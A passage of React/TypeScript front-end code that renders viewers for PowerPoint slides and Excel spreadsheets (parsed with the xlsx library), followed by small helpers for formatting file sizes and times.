            className={"sheet-tab" + (i === active ? " active" : "")}
            onClick={() => setActive(i)}
          >
            {s.label}
          </button>
        ))}
      </div>
      <div className="pptx-slide">
        <div className="pptx-slide-meta">{t("rail.pptx_slide_of", { current: active + 1, total: slides.length })}</div>
        {slide.lines.length ? (
          <div className="pptx-slide-text">
            {slide.lines.map((line, i) => (
              <p key={i} className={i === 0 ? "pptx-slide-title" : undefined}>
                {line}
              </p>
            ))}
          </div>
        ) : (
          <p className="rail-muted">{t("rail.pptx_no_text")}</p>
        )}
        {slide.images.length > 0 && (
          <div className="pptx-slide-images">
            {slide.images.map((src, i) => (
              <img key={i} src={src} alt="" className="pptx-slide-image" />
            ))}
          </div>
        )}
      </div>
    </div>
  );
}

function SheetViewer({ dataUrl, absPath }: { dataUrl: string; absPath?: string }) {
  const { t } = useTranslation();
  const [sheets, setSheets] = useState<{ name: string; rows: unknown[][] }[] | null>(null);
  const [error, setError] = useState("");
  const [active, setActive] = useState(0);

  useEffect(() => {
    let cancelled = false;
    setSheets(null);
    setError("");
    setActive(0);
    arrayBufferFromBinarySource(dataUrl, absPath)
      .then(async (ab) => {
        const XLSX = await import("xlsx");
        if (cancelled) return;
        const wb = XLSX.read(new Uint8Array(ab), { type: "array" });
        setSheets(
          wb.SheetNames.map((name) => ({
            name,
            rows: XLSX.utils.sheet_to_json(wb.Sheets[name], { header: 1, defval: "" }) as unknown[][],
          })),
        );
      })
      .catch((e) => !cancelled && setError(String(e?.message || e)));
    return () => {
      cancelled = true;
    };
  }, [dataUrl, absPath]);

  if (error) return <div className="rail-error artifact-table-note">{t("rail.sheet_error", { error })}</div>;
  if (!sheets) return <div className="rail-muted artifact-table-note">{t("rail.sheet_parsing")}</div>;
  const sheet = sheets[active];
  return (
    <div className="sheet-viewer">
      {sheets.length > 1 && (
        <div className="sheet-tabs">
          {sheets.map((s, i) => (
            <button key={s.name} className={"sheet-tab" + (i === active ? " active" : "")} onClick={() => setActive(i)}>
              {s.name}
            </button>
          ))}
        </div>
      )}
      {sheet.rows.length ? <GridTable rows={sheet.rows} /> : <div className="rail-muted artifact-table-note">{t("rail.sheet_empty")}</div>}
    </div>
  );
}

function formatBytes(bytes: number): string {
  if (!Number.isFinite(bytes)) return "";
  if (bytes < 1024) return `${bytes} B`;
  if (bytes < 1024 * 1024) return `${(bytes / 1024).toFixed(1)} KB`;
  return `${(bytes / (1024 * 1024)).toFixed(1)} MB`;
}

function formatTime(epochSeconds: number): string {
  if (!epochSeconds) return "";
  return new Date(epochSeconds * 1000).toLocaleTimeString(undefined, { hour: "numeric", minute: "2-digit" });
}
